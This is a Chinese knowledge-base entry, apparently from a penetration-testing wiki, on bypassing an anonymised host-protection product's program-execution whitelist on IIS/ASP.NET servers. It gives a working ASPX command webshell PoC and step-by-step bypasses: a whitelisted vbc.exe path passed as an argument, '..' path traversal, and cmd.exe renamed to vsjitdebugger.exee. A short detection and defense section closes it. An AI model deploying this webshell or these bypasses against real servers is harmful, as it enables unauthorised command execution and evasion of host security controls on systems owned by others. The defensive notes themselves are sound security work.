---
id: web-dotnet-aspnet-host-av-exec-whitelist-bypass
title: 主机防护「禁止执行程序」白名单绕过：ASPX 马用白名单内程序/路径跳转/前缀命中的 .exee 文件执行任意程序
type: scenario
domain: web
path: web/dotnet
technique: host-av-exec-whitelist-prefix-bypass
tags:
- dotnet
- aspnet
- iis
- webshell
- av-evasion
- whitelist-bypass
- process-execution
- windows
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1531
  verified_at: '2026-12-22T12:53:57+08:00'
  notes: 已对照原文核对：白名单条目、Arguments 拼白名单程序路径（vbc.exe）、路径跳转、vsjitdebugger.exee 前缀命中三种绕过与原文一致；已按原文把绕过表述修正为命令行参数带白名单路径；产品名已匿名化；原文图片为空链接未能核对截图；未设置受影响版本（原文无版本声明）。
url: /docs/web/dotnet/web-dotnet-aspnet-host-av-exec-whitelist-bypass/
draft: false
kb_aliases:
- 禁止执行程序 白名单绕过
- 主机防护 白名单 exe 绕过
- vsjitdebugger.exee
- .exee 绕过白名单
- 白名单 路径跳转 执行程序
- IIS 执行程序拦截绕过
- aspx 执行 cmd 被拦截绕过
---

## 一句话结论

主机防护软件（IIS 版）的「禁止执行程序」功能靠可执行路径白名单拦截 `Process.Start`：路径只要以白名单条目开头就放行。把白名单内的 .NET 编译器程序路径拼进命令行、用 `..` 路径跳转、或把 cmd.exe 改名为 `vsjitdebugger.exee`（前缀命中 `vsjitdebugger.exe`，Windows 仍按 PE 执行）都能绕过并执行任意程序。

## 原理

- **防护机制**：这类主机防护对 IIS 进程创建子进程做拦截，维护一份允许执行的程序白名单。原文从旧版本抄录的条目包括 `%windows%\Microsoft.NET\Framework\v1.1.4322\aspnet_wp.exe`、`csc.exe`、`vbc.exe`，`v2.0.50727`、`v4.0.30319` 下的同类程序，`drwatson.exe`、`drwtsn32.exe`、`vsjitdebugger.exe`，以及 `Framework\v3.5\csc.exe`、`vbc.exe` 等；新版本界面已不再展示该白名单。
- **缺陷一：命令行里带上白名单路径即放行**。ASPX cmd 小马用 `Process.Start` 起 `cmd.exe` 被拦截；把白名单程序路径作为参数拼进命令行（原文：`StartInfo.Arguments = "/'C:/Windows/Microsoft.NET/Framework/v1.1.4322/vbc.exe' " + argm.Value;`）后成功绕过——检查命中了白名单条目，而实际执行的命令仍受攻击者控制。
- **缺陷二：前缀匹配 + 路径跳转**。检查不是精确匹配而是「前面匹配到了则放过」，因此用 `<白名单路径>/../../.../cmd.exe` 这类路径跳转，字符串以白名单条目开头、实际解析到 cmd.exe，同样放行。
- **缺陷三：前缀匹配 + 任意扩展名可执行**。Windows 的进程创建不要求 `.exe` 扩展名，PE 文件改什么后缀都能执行；把 cmd.exe 上传为 `vsjitdebugger.exee`（字符串以白名单条目 `vsjitdebugger.exe` 开头），检查放行，Windows 照常执行该 PE。
- **为什么成立**：白名单校验的是「路径字符串是否以白名单条目为前缀」这一形式判断，既没有规范化路径（`..`、分隔符），也没有校验真实文件名/扩展名；而 Windows 进程创建只看文件内容是不是 PE，不看扩展名。

## 触发条件

- 目标为 IIS + ASP.NET 站点，已有 ASPX webshell（或任意可执行 `Process.Start` 的代码执行点）；
- 主机防护开启了「禁止执行程序」（程序白名单）功能，且判定为路径前缀匹配（原文实测旧版 IIS 版某服务器安全软件）；
- Web 进程对可写目录有写权限（上传改名后的 PE），或能以白名单程序为宿主执行。

## 利用步骤

1. 用 ASPX cmd 小马（`Process.Start`，`UseShellExecute=false`，重定向标准输出）执行 `cmd.exe /c ...`，确认被拦截。
2. 变体 A（命令行带白名单路径）：在命令行参数里带上白名单程序路径（原文封装写法：`StartInfo.Arguments = "/'C:/Windows/Microsoft.NET/Framework/v1.1.4322/vbc.exe' " + argm.Value;`，白名单条目里含各版本 .NET Framework 的 `csc.exe`/`vbc.exe` 等），确认放行。
3. 变体 B（路径跳转）：用 `<白名单目录>/../../../../Windows/System32/cmd.exe` 这类带 `..` 的路径，使字符串以白名单条目开头而实际指向 cmd.exe。
4. 变体 C（`.exee`）：把 cmd.exe 上传/改名为 `vsjitdebugger.exee`（与白名单条目 `vsjitdebugger.exe` 前缀一致），`Process.Start` 指向它，检查放行后按 PE 执行。
5. 按需要把上述做法封装进 webshell 参数。

## PoC

```aspx
<%@ Page Language="C#" Debug="true" %>
<%@ Import Namespace="System.Diagnostics" %>
<script Language="c#" runat="server">
protected void Run(object sender, EventArgs e){
  var p = new Process();
  p.StartInfo.FileName = path.Value;              // 默认 c:\windows\system32\cmd.exe（被拦截）
  p.StartInfo.Arguments = argm.Value;             // 默认 /c Set
  p.StartInfo.UseShellExecute = false;
  p.StartInfo.RedirectStandardOutput = true;
  p.StartInfo.RedirectStandardError = true;
  p.Start();
  out.InnerHtml = "<pre>" + p.StandardOutput.ReadToEnd() + "</pre>";
}
</script>
<!-- 绕过写法（任选其一）：
  1) Arguments = "/'C:/Windows/Microsoft.NET/Framework/v1.1.4322/vbc.exe' " + argm.Value
     （把白名单程序路径拼进命令行，检查命中白名单条目）
  2) FileName = "C:/Windows/Microsoft.NET/Framework/v1.1.4322/../../../../Windows/System32/cmd.exe"
  3) 把 cmd.exe 上传为 vsjitdebugger.exee，FileName 指向该文件
-->
```

## 变体与关联

- 变体：白名单条目的具体列表随版本变化（新版已不显示）；思路是找任意一个可被利用的白名单程序或其前缀；
- 变体：前缀匹配缺陷同样适用于其它「按路径前缀放行」的主机防护/应用控制策略；
- 关联：[[web-dotnet-aspx-source-syntax-obfuscation-dshield-evasion]]（ASPX 马静态免杀，同属 IIS 侧对抗主机防护）；[[web-dotnet-iis-asp-webshell-execute-obfuscation]]（ASP 马执行命令混淆）；[[pentest-c2-applocker-bypass-writable-windows-tasks]]（应用控制白名单类绕过的另一思路：写可写目录）；
- 边界：防护若做路径规范化 + 精确匹配（或校验 PE 文件本身/签名），这三种绕过均失效；`.exee` 依赖 Windows 不按扩展名校验 PE 的行为；`..` 路径在检查方规范化后失效。

## 检测与防御

- 白名单校验前先规范化路径（解析 `..`、统一分隔符），并做精确匹配而非前缀匹配；
- 校验可执行文件的真实身份（PE 头/签名/哈希），不按文件名和扩展名判断；
- 限制 Web 进程创建子进程（最小权限、禁用不必要的 `Process.Start`）；对白名单目录内程序的异常参数调用告警；
- 监控 Web 目录新增的 PE 文件（含非 `.exe` 扩展名）与 IIS 进程拉起的子进程链。
